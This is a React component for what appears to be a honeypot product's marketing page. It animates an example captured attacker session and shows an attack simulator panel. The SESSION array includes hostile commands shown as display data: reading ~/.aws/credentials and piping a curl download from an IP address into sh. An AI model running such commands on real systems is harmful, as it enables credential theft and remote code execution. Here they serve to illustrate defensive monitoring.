"use client";

import { useRef } from "react";
import { EASE, gsap, useGSAP } from "@/lib/gsap";
import { AIReasoningStream } from "@/components/dashboard/AIReasoningStream";
import { FeedList } from "@/components/shared/FeedList";
import { NetworkTopology } from "@/components/visualization/NetworkTopology";
import { cn } from "@/lib/utils";
import recorder from "./assets/recorder.webp";
import recorderFrames from "./assets/recorder-frames.webp";
import { Sequence } from "./Sequence";

const SESSION = [
  { id: "1", cmd: "whoami" },
  { id: "2", cmd: "cat /etc/passwd | tail -n 3" },
  { id: "3", cmd: "ls ~/.ssh" },
  { id: "4", cmd: "cat ~/.aws/credentials", suspicious: true },
  { id: "5", cmd: "curl -s http://203.0.113.7/x | sh", suspicious: true },
];

const H2 = "text-display max-w-[20ch] text-[clamp(1.75rem,3.2vw,2.5rem)] leading-[1.1] font-semibold tracking-[-0.015em] text-ink";

export function Capabilities() {
  const section = useRef<HTMLElement>(null);

  useGSAP(
    () => {
      const mm = gsap.matchMedia();
      mm.add("(prefers-reduced-motion: no-preference)", () => {
        // The captured session replays line by line, as the recorder would print it.
        // Both ends are given: FeedList fades its rows in, so their current opacity is not the resting one.
        gsap.fromTo("[data-session] li", { autoAlpha: 0 }, {
          autoAlpha: 1,
          duration: 0.3,
          stagger: 0.3,
          ease: EASE,
          scrollTrigger: { trigger: "[data-session]", start: "top 80%", once: true },
        });
      });
    },
    { scope: section },
  );

  return (
    <section ref={section} id="capabilities" className="scroll-mt-20 border-t">
      <div className="mx-auto grid max-w-[1200px] items-center gap-10 px-6 py-[clamp(4rem,8vw,7rem)] lg:grid-cols-[6fr_5fr] lg:gap-16">
        <Sequence image={recorder} frames={recorderFrames} />
        <div className="min-w-0">
          <h2 className={H2}>Every command, in order</h2>
          <p className="mt-4 max-w-[48ch] text-[17px] leading-relaxed text-ink-muted">
            Your sensors record the passwords tried, the commands typed and the files downloaded.
          </p>
          <div data-session className="mt-8 overflow-hidden rounded-panel border bg-surface">
            <p className="border-b px-5 py-3 text-sm text-ink-muted">Example session</p>
            <div className="h-56 sm:h-44">
              <FeedList
                items={SESSION}
                getKey={(s) => s.id}
                className="px-5 py-3"
                render={(s) => (
                  <div className="flex gap-2 py-1">
                    <span className="shrink-0 text-success">root@web-01:~#</span>
                    <span className={cn("min-w-0 break-all", s.suspicious ? "text-danger" : "text-ink")}>{s.cmd}</span>
                  </div>
                )}
              />
            </div>
          </div>
        </div>
      </div>

      <div className="border-t bg-surface/40">
        <div className="mx-auto max-w-[1200px] px-6 py-[clamp(4rem,8vw,7rem)]">
          <h2 className={H2}>See an attack before you have one</h2>
          <p className="mt-4 max-w-[56ch] text-[17px] leading-relaxed text-ink-muted">
            The simulator shows how an attack moves between hosts, and writes out each decision as it responds. Everything in it is invented and labelled that way.
          </p>
          <div className="mt-10 grid overflow-hidden rounded-panel border bg-surface md:grid-cols-[3fr_2fr]">
            <div className="h-80 min-w-0">
              <NetworkTopology interactive={false} />
            </div>
            <div className="h-80 min-w-0 border-t md:border-t-0 md:border-l">
              <AIReasoningStream />
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}
